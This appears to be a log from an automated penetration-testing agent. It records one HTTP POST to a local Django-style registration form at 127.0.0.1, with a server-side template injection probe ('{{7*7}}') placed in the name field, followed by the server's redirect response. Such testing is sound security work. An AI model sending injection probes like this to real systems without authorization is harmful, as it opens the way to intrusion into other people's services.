# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4
- **Identifier**: post_step1_ssti_fix_csrf
- **Call ID**: 3Ix8jjsUNU0TQ2LQe9IxgLyT2Ux

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: |-
    Cookie: csrftoken=RgMIzaZLSc85Ab5sudbHmNDIb73GKi0D
    Referer: http://127.0.0.1:32831/accounts/register/step1/
    Content-Type: application/x-www-form-urlencoded
https: auto
method: POST
post-params: csrfmiddlewaretoken=LSMBCJYQn4dvw0Z9Iksj19jIgVXA41IKsYo91JNr56bqW1Ur2ntQdMMghSQ6E9yd&name={{7*7}}&password=TestPassword123
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32831/accounts/register/step1/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32831/accounts/register/step1/)
[info] request packet (507 bytes):
POST /accounts/register/step1/ HTTP/1.1
Host: 127.0.0.1:32831
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: csrftoken=RgMIzaZLSc85Ab5sudbHmNDIb73GKi0D
Referer: http://127.0.0.1:32831/accounts/register/step1/
Content-Type: application/x-www-form-urlencoded
Content-Length: 132

csrfmiddlewaretoken=LSMBCJYQn4dvw0Z9Iksj19jIgVXA41IKsYo91JNr56bqW1Ur2ntQdMMghSQ6E9yd&name=%7B%7B7%2A7%7D%7D&password=TestPassword123
[info] remote 127.0.0.1:32831 is open
[info] dns: 181ns, connect: 184.442µs, server: 21.165936ms, total: 21.936562ms
[info] response: HTTP/1.1 302 Found (body size: 0)
[info] request packet [size:507] saved to /home/djx/yakit-projects/temp/http-request-1904596948.txt
[info] response packet [size:479] saved to /home/djx/yakit-projects/temp/http-response-1220593652.txt
[info] response packet (479 bytes):
HTTP/1.1 302 Found
Date: Fri, 04 Dec 2026 11:43:15 GMT
Server: WSGIServer/0.2 CPython/3.9.2
Content-Type: text/html; charset=utf-8
Location: /accounts/register/step2/
X-Frame-Options: DENY
Vary: Cookie
X-Content-Type-Options: nosniff
Referrer-Policy: same-origin
Cross-Origin-Opener-Policy: same-origin
Set-Cookie:  sessionid=cl3ioiaq390tgm5t0zdnves1qu9djf3e; expires=Fri, 04 Dec 2026 11:43:15 GMT; HttpOnly; Max-Age=1209600; Path=/; SameSite=Lax
Content-Length: 0


``````````

## STDERR

(empty)
